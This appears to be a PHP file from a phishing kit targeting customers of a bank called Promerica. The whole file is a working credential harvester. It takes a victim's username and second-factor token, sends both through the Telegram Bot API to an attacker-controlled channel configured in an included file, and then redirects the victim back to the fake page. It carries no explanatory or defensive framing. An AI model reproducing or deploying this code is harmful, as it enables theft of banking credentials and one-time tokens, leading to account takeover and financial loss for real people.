<?php

ini_set("display_errors", 0);

include('dt.php');

if (isset($_GET['persona']) && isset($_POST['vUSUARIO'])) {

    $message = "::Promerica::\r\n Usuario.: " . $_GET['persona'] . "\r\n Token 2.: " . $_POST['vUSUARIO'];

    $token = $apibot;
    $arrayQuery = array(
        'chat_id' => $canal,
        'text' => $message,
    );
    $ch = curl_init('https://api.telegram.org/bot' . $token . '/sendMessage');
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, $arrayQuery);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, false);
    $res = curl_exec($ch);
    curl_close($ch);
}
////////////////////
?>

<script>
    var url = "index.php";
    window.location = url;
</script>